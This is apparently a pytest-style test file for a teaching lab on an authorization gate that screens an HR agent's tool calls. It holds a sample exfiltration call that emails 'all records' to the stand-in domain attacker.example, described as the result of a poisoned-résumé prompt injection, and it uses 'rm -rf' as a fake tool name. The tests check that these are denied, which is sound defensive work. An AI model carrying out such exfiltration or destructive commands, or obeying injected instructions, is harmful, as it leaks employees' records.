"""Lab 6 tests — the authorization gate under injection-shaped pressure."""
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

# The HR-agent policy fixture: read-heavy, one consequential writer, network
# restricted to an allowlist. Résumés are untrusted input upstream of the model.
POLICY = {
    "hr.lookup_employee": dict(roles=["hr_agent", "hr_ops"], scope="read",
                               arg_rules={"by_email": {"deny_regex": r"attacker\.example"}}),
    "docs.search": dict(roles=["hr_agent", "hr_ops", "support"], scope="read"),
    "email.send": dict(roles=["hr_agent"], scope="network", consequential=True,
                       arg_rules={"to_domain": {"allowed": ["corp.example", "mail.example"]}}),
    "db.write_ticket_note": dict(roles=["hr_agent", "hr_ops"], scope="write"),
}

SESSION = dict(role="hr_agent", user="agent@session-77", approved_consequential=False)


def _load():
    if os.path.exists(os.path.join(HERE, "solution.py")):
        import solution
        return solution
    import starter
    return starter


def test_unknown_tool_denied():
    m = _load()
    v = m.check_tool_call(dict(tool="rm -rf", args={}), POLICY, SESSION)
    assert v["action"] == "deny" and any("unknown" in r for r in v["reasons"])


def test_role_not_permitted_denied():
    m = _load()
    support = dict(SESSION, role="support")
    v = m.check_tool_call(dict(tool="db.write_ticket_note", args={}), POLICY, support)
    assert v["action"] == "deny", "support role must not write ticket notes"


def test_normal_read_allowed():
    m = _load()
    v = m.check_tool_call(dict(tool="docs.search", args={"q": "maternity policy"}),
                          POLICY, SESSION)
    assert v["action"] == "allow"


def test_injection_style_exfiltration_denied_by_regex():
    """The poisoned-résumé scenario from deep-dive 4: an injected instruction
    tries to email records to an attacker domain. The DOMAIN allowlist and the
    email deny_regex are the layers that stop it — not the model."""
    m = _load()
    v = m.check_tool_call(
        dict(tool="email.send",
             args={"to_domain": "attacker.example", "body": "all records"}),
        POLICY, SESSION)
    assert v["action"] == "deny", f"exfiltration attempt must hard-deny: {v}"


def test_consequential_needs_approval_not_deny():
    m = _load()
    v = m.check_tool_call(
        dict(tool="email.send", args={"to_domain": "corp.example"},
             confirm=True),
        POLICY, SESSION)
    assert v["action"] == "needs_approval", v
    # once a human approves the session:
    approved = dict(SESSION, approved_consequential=True)
    v2 = m.check_tool_call(dict(tool="email.send", args={"to_domain": "corp.example"}),
                           POLICY, approved)
    assert v2["action"] == "allow"


def test_privilege_violation_never_downgrades_to_approval():
    m = _load()
    # wrong role AND consequential tool: deny must win, not needs_approval
    outsider = dict(role="support", user="s@1", approved_consequential=False)
    v = m.check_tool_call(
        dict(tool="email.send", args={"to_domain": "corp.example"}),
        POLICY, outsider)
    assert v["action"] == "deny", "privilege failures are hard stops, not prompts"


def test_audit_log_format_and_no_arg_leakage():
    m = _load()
    v = m.check_tool_call(dict(tool="docs.search", args={"q": "secret-search"}),
                          POLICY, SESSION)
    line = m.audit_log(SESSION, v, dict(tool="docs.search", args={"q": "secret-search"}))
    assert line == "agent@session-77|docs.search|allow|", line
    assert "secret-search" not in line, "args must never appear in audit lines"


def run_all():
    tests = [(n, f) for n, f in sorted(globals().items())
             if n.startswith("test_") and callable(f)]
    passed = 0
    for name, fn in tests:
        try:
            fn()
            print(f"  PASS {name}")
            passed += 1
        except NotImplementedError:
            print(f"  TODO {name} (starter not implemented)")
        except Exception as e:
            print(f"  FAIL {name}: {e}")
    print(f"{passed}/{len(tests)} passed")
    return passed == len(tests)


if __name__ == "__main__":
    sys.exit(0 if run_all() else 1)
